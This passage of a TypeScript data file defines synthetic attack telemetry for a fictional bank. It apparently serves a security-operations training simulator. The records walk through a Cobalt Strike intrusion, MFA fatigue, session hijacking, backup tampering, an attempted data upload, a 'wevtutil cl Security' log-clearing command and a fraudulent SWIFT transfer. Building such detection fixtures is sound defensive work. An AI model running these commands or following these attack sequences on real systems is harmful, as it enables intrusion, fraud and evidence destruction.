    raw: { "sophos.event_type": "Process", "sophos.detection_name": "Linux/Dropper-A",
           "sophos.action": "alert", "source.ip": "198.51.100.97",
           "action_result": "allowed" }
  },
];

// ── QuantumBank Corp. (CrowdStrike Falcon Elite + Okta + CyberArk + Zscaler) ──
// Chain A: MFA fatigue → Cobalt Strike → session takeover in core banking
// Chain B: CyberArk vault abuse - unauthorized privilege escalation
// Chain C: Rogue trading - market manipulation via authorized account
const QUANTUMBANK_ATTACKS: TelemetryEvent[] = [
  // ── Chain A ──────────────────────────────────────────────────────────────
  // One intrusion: a mail attachment starts a beacon on m.huber's workstation, the beacon's C2 is only
  // alerted on (not blocked), the operator captures m.huber's Okta password, then pushes MFA from Moldova
  // until it is approved and takes a CoreBanking token.
  {
    id: "qb_a1", ts: "2026-05-10T08:31:00.000Z", is_detection: true, source: "edr", event_type: "process_create",
    severity: "medium", vendor: "CrowdStrike Falcon", hostname: "WKS-QB-012", user_email: "m.huber@quantumbank.ch", src_ip: "10.100.1.12",
    description: "OUTLOOK.EXE on WKS-QB-012 spawned a process masquerading as svchost.exe from a user-writable temp folder, and CrowdStrike raised a detection on it",
    mitre_technique: "T1036.005",
    process: { name: "svchost.exe", pid: 9912, parent_name: "OUTLOOK.EXE", parent_pid: 3200, user: "m.huber",
               path: "C:\\Users\\m.huber\\AppData\\Local\\Temp\\svchost.exe",
               cmdline: "C:\\Users\\m.huber\\AppData\\Local\\Temp\\svchost.exe -k netsvcs",
               hash: { sha256: "dfcfb9d9e92004fe8ed31789a3791a8f57ee892b55245360e00da328e1ccb0bd" } },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "threat.name": "CobaltStrike.beacon.v4", "crowdstrike.CommandLine": "C:\\Users\\m.huber\\AppData\\Local\\Temp\\svchost.exe -k netsvcs", "crowdstrike.FileName": "svchost.exe", "crowdstrike.FilePath": "C:\\Users\\m.huber\\AppData\\Local\\Temp\\", "crowdstrike.ParentBaseFileName": "OUTLOOK.EXE", "crowdstrike.UserName": "m.huber", "crowdstrike.SHA256HashData": "dfcfb9d9e92004fe8ed31789a3791a8f57ee892b55245360e00da328e1ccb0bd", "action_result": "allowed", "crowdstrike.SeverityName": "MEDIUM" }
  },
  {
    // The workstation segment's threat profile is set to alert, so the C2 session is logged and goes through.
    id: "qb_a2", ts: "2026-05-10T08:34:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "Palo Alto Networks PAN-OS", src_ip: "10.100.1.12", dst_ip: "198.51.100.199", dst_port: 443,
    description: "Palo Alto logged threat signature 94201 on an outbound HTTPS session from WKS-QB-012 to 198.51.100.199 and allowed it (alert-only profile)",
    mitre_technique: "T1071.001",
    raw: { "pan.action": "alert", "pan.threat_name": "Cobalt-Strike-C2-Malleable-Profile", "pan.threat_id": "94201", "pan.threat_severity": "critical", "action_result": "allowed" }
  },
  {
    id: "qb_a3", ts: "2026-05-10T08:55:00.000Z", source: "okta", event_type: "mfa_challenge",
    severity: "medium", vendor: "Okta", user_email: "m.huber@quantumbank.ch", src_ip: "198.51.100.197",
    description: "m.huber's correct password was entered from Moldova, then 14 Okta Verify pushes were sent until #14 was approved (MFA fatigue)",
    mitre_technique: "T1621",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "okta.debugContext.debugData.riskLevel": "CRITICAL", "okta.outcome.result": "SUCCESS", "okta.client.ipAddress": "198.51.100.197", "okta.client.geographicalContext.country": "Moldova", "okta.authenticationContext.externalSessionId": "102aK7pQzX2mNvBc9wRt4Yz1D", "action_result": "allowed" }
  },
  {
    id: "qb_a4", ts: "2026-05-10T09:15:00.000Z", source: "okta", event_type: "auth_success",
    severity: "critical", vendor: "Okta", user_email: "m.huber@quantumbank.ch", src_ip: "198.51.100.197",
    description: "An OAuth token for CoreBanking-System was granted to m.huber's existing session from 198.51.100.197 (MD)",
    mitre_technique: "T1528",
    raw: { "okta.eventType": "app.oauth2.as.token.grant", "okta.target.displayName": "CoreBanking-System", "okta.debugContext.debugData.riskLevel": "CRITICAL", "okta.client.ipAddress": "198.51.100.197", "okta.outcome.result": "SUCCESS", "okta.authenticationContext.externalSessionId": "102aK7pQzX2mNvBc9wRt4Yz1D", "action_result": "allowed" }
  },
  // ── Chain B ──────────────────────────────────────────────────────────────
  {
    id: "qb_b1", ts: "2026-05-10T11:00:00.000Z", source: "iam", event_type: "auth_success",
    severity: "medium", vendor: "CyberArk PAM", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.20",
    description: "l.brunner checked out svc-db-admin from CyberArk vault (no change ticket)",
    mitre_technique: "T1078.002",
    raw: { "act": "Retrieve Password", "cs2": "DatabaseAdmins", "duser": "svc-db-admin@sqlprod01", "action_result": "allowed" }
  },
  {
    id: "qb_b2", ts: "2026-05-10T11:08:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "medium", vendor: "AWS CloudTrail", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.20",
    description: "l.brunner turned off deletion protection and automated backups on the qb-trades-db01 database - no change ticket on file",
    mitre_technique: "T1490",
    raw: { "aws.cloudtrail.eventName": "ModifyDBInstance", "aws.cloudtrail.eventSource": "rds.amazonaws.com", "aws.cloudtrail.request_parameters.dBInstanceIdentifier": "qb-trades-db01", "aws.cloudtrail.request_parameters.deletionProtection": "false", "aws.cloudtrail.request_parameters.backupRetentionPeriod": "0", "aws.cloudtrail.request_parameters.applyImmediately": "true", "aws.cloudtrail.awsRegion": "eu-central-2", "action_result": "allowed" }
  },
  {
    id: "qb_b3", ts: "2026-05-10T11:20:00.000Z", source: "proxy", event_type: "http_request",
    severity: "high", vendor: "Zscaler Internet Access", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.20",
    description: "l.brunner attempted upload of trading-positions-may2026.pdf to transfer.sh - blocked by DLP, confidential financial data violation",
    mitre_technique: "T1567",
    raw: { "zscaler.action": "Blocked", "zscaler.dlp_scan": "confidential_financial_data", "zscaler.filename": "trading-positions-may2026.pdf", "zscaler.dlp_dict_matches": "Confidential - Financial Records / Trading Positions (312 matches)", "action_result": "blocked" }
  },
  {
    // The session the log clearing runs in: l.brunner opens RDP to the admin server through the CyberArk PSM.
    id: "qb_b3b", ts: "2026-05-10T11:27:00.000Z", source: "iam", event_type: "auth_success",
    // A PSM Connect is written by the PSM server's Vault session: the record's station (shost) is the PSM server,
    // the same address the target's logon (qb_b3c) shows as its source, not the analyst's desktop.
    severity: "medium", vendor: "CyberArk PAM", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.0.45",
    description: "l.brunner opened an RDP session to SRV-QB-ADMIN01 through the CyberArk PSM with his own account (ad hoc connection), no change ticket",
    mitre_technique: "T1021.001",
    raw: { "act": "PSM Connect", "shost": "10.100.0.45", "cs2": "PSM-AdHoc", "duser": "l.brunner", "dhost": "SRV-QB-ADMIN01", "app": "PSM-RDP", "action_result": "allowed" }
  },
  {
    id: "qb_b3c", ts: "2026-05-10T11:27:20.000Z", source: "edr", event_type: "auth_success",
    authentication: { method: "Kerberos", result: "success", logon_type: 10 },
    severity: "low", vendor: "CrowdStrike Falcon", hostname: "SRV-QB-ADMIN01", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.10",
    description: "Falcon recorded a RemoteInteractive logon on SRV-QB-ADMIN01 from the PSM server for the session l.brunner opened",
    mitre_technique: "T1021.001",
    raw: { "crowdstrike.event_simpleName": "UserLogon", "crowdstrike.LogonType": "10", "crowdstrike.UserName": "l.brunner", "crowdstrike.ComputerName": "SRV-QB-ADMIN01", "crowdstrike.RemoteAddressIP4": "10.100.0.45", "action_result": "allowed" }
  },
  {
    id: "qb_b4", ts: "2026-05-10T11:32:00.000Z", is_detection: true, source: "edr", event_type: "process_create",
    severity: "critical", vendor: "CrowdStrike Falcon", hostname: "SRV-QB-ADMIN01", src_ip: "10.100.1.10",
    description: "wevtutil.exe cl Security ran as l.brunner on SRV-QB-ADMIN01; CrowdStrike terminated the process",
    mitre_technique: "T1685.005",
    process: { name: "wevtutil.exe", pid: 6621, parent_name: "cmd.exe", parent_pid: 6620, user: "l.brunner", cmdline: "wevtutil.exe cl Security" },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "crowdstrike.Technique": "Clear Windows Event Logs", "threat.technique.id": "T1685", "threat.technique.subtechnique.id": "T1685.005", "crowdstrike.Tactic": "Defense Impairment", "crowdstrike.SeverityName": "Critical", "crowdstrike.PatternDispositionDescription": "Process Terminated", "action_result": "process_killed", "process.killed": "true" }
  },
  // ── Chain C ──────────────────────────────────────────────────────────────
  {
    id: "qb_c1", ts: "2026-05-10T13:30:00.000Z", source: "okta", event_type: "auth_success",
    severity: "medium", vendor: "Okta", user_email: "a.keller@quantumbank.ch", src_ip: "10.100.1.44",
    description: "The same Okta session id for a.keller is in use from 10.100.1.44 and from an Amsterdam IP at the same time",
    mitre_technique: "T1563",
    raw: { "okta.eventType": "user.session.start", "okta.client.ipAddress": "10.100.1.44", "okta.debugContext.debugData.riskLevel": "LOW", "okta.outcome.result": "SUCCESS", "okta.authenticationContext.externalSessionId": "102TnZ8pQzWQdOBcAnJ3wKk1A", "okta.debugContext.debugData.behaviors": "New IP=POSITIVE", "action_result": "allowed" }
  },
  // The hijacked session calls the core-banking API from outside: the API's own access log records it (Zscaler
  // only sees the bank's own users' traffic, never an outside client's requests to the bank).
  webAccess(QB_COREBANK, { id: "qb_c2", ts: "2026-05-10T13:38:00.000Z", srcIp: "198.51.100.224", geo: { country: "Netherlands", city: "Amsterdam" },
    path: "/api/v2/orders", query: "account=QB-ALL&limit=10000", status: 200, bytes: 4_812_904, ua: QB_C_UA, severity: "medium", mitre: "T1213", tactic: "Collection",
    description: "The core-banking API access log: GET /api/v2/orders?account=QB-ALL&limit=10000 from 198.51.100.224 (Amsterdam) returned 10,000 client trading positions; the same address holds a.keller's Okta session" }),
  chainAlert({ id: "qb_c2b", ts: "2026-05-10T13:38:30.000Z", name: "One Okta session used from two locations at once", product: "Azure Sentinel", severity: "High", mitre: "T1550.004", user: "a.keller@quantumbank.ch", ip: "198.51.100.224", props: {"Session Locations": "10.100.1.44 (office); 198.51.100.224 (Amsterdam)", "Concurrent": "true"}, description: "Sentinel raised a High alert for a.keller: the same Okta session in use from the office (10.100.1.44) and from 198.51.100.224 (Amsterdam) at the same time." }),
  webAccess(QB_COREBANK, { id: "qb_c3", ts: "2026-05-10T13:45:00.000Z", srcIp: "198.51.100.224", geo: { country: "Netherlands", city: "Amsterdam" },
    method: "POST", path: "/api/v2/orders/batch", status: 202, bytes: 2_184, sent: 311_620, ua: QB_C_UA, severity: "high", mitre: "T1078", tactic: "Initial Access",
    description: "The core-banking API access log: POST /api/v2/orders/batch from 198.51.100.224 (Amsterdam) was accepted: 623 sell orders worth CHF 19 million, eight minutes after the positions were pulled" }),
  {
    id: "qb_c4", ts: "2026-05-10T13:52:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.224", geo: { country: "Netherlands", city: "Amsterdam" },
    description: "An attempt from the Amsterdam IP to delete audit log files in S3 was blocked by write-protection (Object Lock)",
    mitre_technique: "T1685.002",
    raw: { "aws.cloudtrail.eventName": "DeleteObject", "aws.cloudtrail.requestParameters.bucketName": "qb-audit-logs-immutable", "aws.cloudtrail.requestParameters.key": "trading/audit-2026-05-07.log.gz", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-trading-okta-role/a.keller@quantumbank.ch", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAQB7TRD4KLEXAMPLE", "aws.cloudtrail.recipientAccountId": "208340629191", "aws.cloudtrail.errorCode": "AccessDenied", "aws.cloudtrail.errorMessage": "Access Denied because object protected by object lock.", "aws.cloudtrail.sourceIPAddress": "198.51.100.224", "action_result": "blocked" }
  },
  // ── Chain D - SWIFT password spray → core banking session hijack ──────────
  {
    id: "qb_d1", ts: "2026-05-10T18:20:00.000Z", source: "okta", event_type: "auth_failure",
    severity: "high", vendor: "Okta", src_ip: "198.51.100.203",
    description: "Okta recorded 94 password-guessing attempts targeting the SWIFT-Operators group",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "INVALID_CREDENTIALS",
           "okta.debugContext.debugData.riskLevel": "HIGH", "source.ip": "198.51.100.203",
           "source.geo.country_name": "Russia", "action_result": "deny" }
  },
  {
    id: "qb_d2", ts: "2026-05-10T18:23:00.000Z", source: "okta", event_type: "account_lockout",
    severity: "high", vendor: "Okta", src_ip: "198.51.100.203",
    description: "Okta locked the b.schwarzer SWIFT account after exceeding the failed-login threshold",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    raw: { "okta.eventType": "user.account.lock",
           "okta.target.alternateId": "b.schwarzer@quantumbank.ch", "okta.target.type": "User",
           "okta.outcome.result": "SUCCESS", "okta.outcome.reason": "LOCKED_OUT",
           "source.ip": "198.51.100.203", "action_result": "deny" }
  },
  {
    id: "qb_d3", ts: "2026-05-10T18:25:00.000Z", source: "okta", event_type: "auth_success",
    severity: "critical", vendor: "Okta", src_ip: "198.51.100.203",
    user_email: "h.weber@quantumbank.ch",
    description: "Okta sign-in succeeded for h.weber from 198.51.100.203 (RU) on a device not seen before",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "SUCCESS",
           "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.riskLevel": "CRITICAL",
           "okta.debugContext.debugData.behaviors": "New Device=POSITIVE, New Geo-Location=POSITIVE",
           "source.ip": "198.51.100.203", "source.geo.country_name": "Russia",
           "source.geo.city_name": "Saint Petersburg",
           "action_result": "allowed" }
  },
  chainAlert({ id: "qb_d3b", ts: "2026-05-10T18:25:40.000Z", name: "Password spray against a privileged group followed by a new-device sign-in", product: "Azure Sentinel", severity: "High", mitre: "T1110.003", user: "h.weber@quantumbank.ch", ip: "198.51.100.203", props: {"Failed Attempts": "19", "Target Group": "SWIFT-Operators", "New Device": "true", "Successful Account": "h.weber"}, description: "Sentinel raised a High alert: 19 failed Okta sign-ins against the SWIFT-Operators group, then a sign-in for h.weber from 198.51.100.203 on a device not seen before." }),
  {
    id: "qb_d4", ts: "2026-05-10T18:27:00.000Z", source: "proxy", event_type: "http_request",
    severity: "critical", vendor: "Zscaler Internet Access", src_ip: "198.51.100.203",
    user_email: "h.weber@quantumbank.ch",
    description: "A POST to /swift/api/v3/transfers for CHF 4.2 million was submitted as h.weber from 198.51.100.203",
    mitre_technique: "T1657", mitre_tactic: "Impact",
    raw: { "zscaler.action": "Allowed", "url.domain": "corebanking.quantumbank.ch", "url.path": "/swift/api/v3/transfers",
           "http.request.method": "POST",
           "source.ip": "198.51.100.203",
           "action_result": "allowed" }
  },
];

// ─────────────────────────────────────────────────────────────────────────────
// Company registry
// ─────────────────────────────────────────────────────────────────────────────

// Event pools keyed by company id (NexaCorp events come from benignEvents.ts)
export const COMPANY_EVENTS: Record<string, TelemetryEvent[]> = {
  // Ordinary cloud traffic (benignCloud.ts): a story's row on a vault, a cluster or a workload identity is never the only one of its kind.
  rocketstack:  [...ROCKETSTACK_EVENTS, ...benignCloud("rocketstack", ROCKETSTACK_EVENTS)],
  // The Microsoft 365 companies hold Teams meetings: their audit records are ordinary noise (benignMeetings.ts).
  medcore:      [...MEDCORE_EVENTS, ...benignCloud("medcore", MEDCORE_EVENTS), ...benignMeetings("medcore", "2026-05-11", meetingPeople(MEDCORE_EVENTS, "medcorehealth.org"), ["Cardiology morning handover", "Ward capacity review"])],
  globallogis:  [...GLOBALLOGIS_EVENTS, ...benignMeetings("globallogis", "2026-05-11", meetingPeople(GLOBALLOGIS_EVENTS, "globallogis.de"), ["Hub Frankfurt daily stand-up", "Carrier rates review"])],
  quantumbank:  [...QUANTUMBANK_EVENTS, ...benignMeetings("quantumbank", "2026-05-11", meetingPeople(QUANTUMBANK_EVENTS, "quantumbank.ch"), ["Private banking desk sync", "Quarterly risk committee prep"])],
};

// Attack pools keyed by company id - 3 chains × 4 events each (attackChainLen=4)
export const COMPANY_ATTACKS: Record<string, TelemetryEvent[]> = {
  nexacorp:    NEXACORP_ATTACKS,
  rocketstack: ROCKETSTACK_ATTACKS,
  medcore:     MEDCORE_ATTACKS,
  globallogis: GLOBALLOGIS_ATTACKS,
  quantumbank: QUANTUMBANK_ATTACKS
};
